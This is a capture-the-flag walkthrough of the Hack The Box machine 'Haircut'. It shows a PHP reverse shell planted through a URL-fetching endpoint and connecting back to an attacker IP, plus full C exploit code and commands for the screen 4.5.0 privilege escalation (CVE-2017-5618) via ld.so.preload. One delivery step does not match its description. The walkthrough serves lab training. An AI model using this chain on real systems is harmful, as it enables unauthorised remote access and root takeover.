


# HTB: Haircut — Writeup
![](images/1.png)
**Target:** `10.129.85.234`  
**Difficulty:** Easy  
**OS:** Linux (Ubuntu 16.04)  
**Attacker shell prompt:** `┌──(iamwhoiam㉿stp369)-[~/haircut]` / `└─$`

## Summary

Haircut is an easy Linux box built around a single misconfigured PHP endpoint that proxies outbound `curl` requests. Exploiting that endpoint as a webshell dropper gives a low-privileged `www-data` shell, and privilege escalation to root comes from a setuid `screen 4.5.0` binary vulnerable to CVE-2017-5618.

## 1. Reconnaissance

### Nmap
![](images/2.png)
```
┌──(iamwhoiam㉿stp369)-[~/haircut]
└─$ nmap -sV -sC -T4 10.129.85.234
```

```
PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.2p2 Ubuntu 4ubuntu2.2 (Ubuntu Linux; protocol 2.0)
80/tcp open  http    nginx 1.10.0 (Ubuntu)
|_http-title: HTB Hairdresser
```

Two open ports: SSH (22) and HTTP (80) running nginx on Ubuntu 16.04.

### Directory brute-force
![](images/3.png)
```
┌──(iamwhoiam㉿stp369)-[~/haircut]
└─$ gobuster dir --url http://10.129.85.234 --wordlist /usr/share/wordlists/dirbuster/directory-list-lowercase-2.3-medium.txt -x php -t 50
```

```
uploads              (Status: 301) [Size: 194] [--> http://10.129.85.234/uploads/]
exposed.php          (Status: 200) [Size: 446]
```

Two interesting hits: a writable `uploads/` directory and an `exposed.php` endpoint.

`exposed.php` turned out to take a URL parameter and issue a server-side `curl` request to it — effectively a remote file-fetch-and-store primitive, with the fetched content saved into `uploads/`.

## 2. Gaining a Foothold

### Staging a PHP reverse shell
![](images/4.1.png)
```
┌──(iamwhoiam㉿stp369)-[~/haircut]
└─$ cp /usr/share/webshells/php/php-reverse-shell.php .

┌──(iamwhoiam㉿stp369)-[~/haircut]
└─$ nano php-reverse-shell.php
```

Edited the connect-back parameters:
![](images/4.png)
```php
$ip = '10.10.14.203';  // attacker IP
$port = 369;
```

### Delivering it through `exposed.php`

Hosted the shell locally (`python3 -m http.server 8000`) and had the vulnerable endpoint fetch it into the web root:

```
┌──(iamwhoiam㉿stp369)-[~/haircut]
└─$ curl http://10.10.14.203:8000/php-reverse-shell.php -o uploads/shell.php
```

### Triggering the shell
![](images/5.png)
```
┌──(iamwhoiam㉿stp369)-[~/haircut]
└─$ curl http://10.129.85.234/uploads/shell.php
```

The first couple of requests hung / timed out (504), but a subsequent request connected back successfully.

### Catching the shell
![](images/6.png)
```
┌──(iamwhoiam㉿stp369)-[~/haircut]
└─$ nc -lvnp 369
```

```
connect to [10.10.14.203] from (UNKNOWN) [10.129.85.234] 33400
Linux haircut 4.4.0-78-generic #99-Ubuntu SMP x86_64 GNU/Linux
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

Landed as `www-data`.

### User flag

```
cat /home/maria/user.txt
```

```
aeee8836939fc6fbe1c8c952fdb888cc
```

## 3. Privilege Escalation

### Enumerating SUID binaries
![](images/7.png)
```
find / -perm /4000 2>/dev/null
```

Among the standard SUID binaries, one stood out:

```
/usr/bin/screen-4.5.0
```

A setuid-root copy of GNU Screen 4.5.0 — vulnerable to **CVE-2017-5618**, a privilege escalation bug where Screen's logging feature can be abused to write arbitrary files as root, because it doesn't drop its elevated privileges when creating the log file.

### Building the privilege-escalation payload

The classic exploit chain for CVE-2017-5618 uses two small C programs injected into the dynamic linker via `/etc/ld.so.preload`:

**`libhax.c`** — runs as a constructor the moment any root-owned, dynamically-linked process starts, and turns a helper binary into a root-owned setuid shell:
![](images/8.png)
```c
#include <stdio.h>
#include <sys/types.h>
#include <unistd.h>
__attribute__ ((__constructor__))
void dropshell(void){
    chown("/tmp/rootshell", 0, 0);
    chmod("/tmp/rootshell", 04755);
    unlink("/etc/ld.so.preload");
    printf("[+] done!\n");
}
```

**`rootshell.c`** — the target binary that `libhax.so` will promote to setuid-root:
![](images/9.png)
```c
#include <stdio.h>
int main(void){
    setuid(0);
    setgid(0);
    seteuid(0);
    setegid(0);
    execvp("/bin/sh", NULL, NULL);
}
```

Compiling:

```
export PATH=/usr/bin:$PATH   # gcc couldn't find cc1 without this
gcc -fPIC -shared -ldl -o /tmp/libhax.so /tmp/libhax.c
gcc -o /tmp/rootshell /tmp/rootshell.c
```

(Both compiled with only harmless implicit-declaration warnings.)

### Abusing `screen`'s SUID logging to write `/etc/ld.so.preload`

```
cd /etc
umask 000
screen -D -m -L ld.so.preload echo -ne "\x0a/tmp/libhax.so"
```

Since `screen-4.5.0` is setuid-root and writes its log file with root's privileges without dropping them first, this created `/etc/ld.so.preload` containing a pointer to `/tmp/libhax.so` — meaning the shared library gets force-loaded into every subsequently-executed dynamically-linked binary, including root-owned ones.

```
screen -ls
```

Triggering any root process load (here, simply invoking `screen -ls` again) fires the constructor in `libhax.so`:

```
[+] done!
```

This confirms `/tmp/rootshell` was `chown`'d to root and given the setuid bit, and `/etc/ld.so.preload` was cleaned up to remove the trace.

### Root shell
![](images/10.png)
```
/tmp/rootshell
id
```

```
uid=0(root) gid=0(root) groups=0(root),33(www-data)
```

### Root flag

```
cat /root/root.txt
```

```
d1e7e403c3867deb17dd212eae5c19e6
```
![](images/11.png)
## 4. Takeaways

- **Exposed proxy/fetch endpoints** (`exposed.php`) that let a user tell the server to download arbitrary remote content are effectively unauthenticated file-upload primitives — treat any "fetch this URL" feature as dangerous.
- **Outdated setuid binaries** are a recurring privilege-escalation vector on older Ubuntu boxes. Checking `find / -perm /4000` against known CVEs (here, CVE-2017-5618 for GNU Screen 4.5.0) is a standard and high-value enumeration step.
- The `ld.so.preload` technique is a generically useful "write-primitive → code execution" escalation pattern whenever a setuid binary can be coerced into writing attacker-controlled content to an arbitrary file.

## Tools Used

- `nmap`
- `gobuster`
- a PHP reverse shell (`php-reverse-shell.php`)
- `gcc`
- `screen` (as the vulnerable setuid binary, CVE-2017-5618)

---

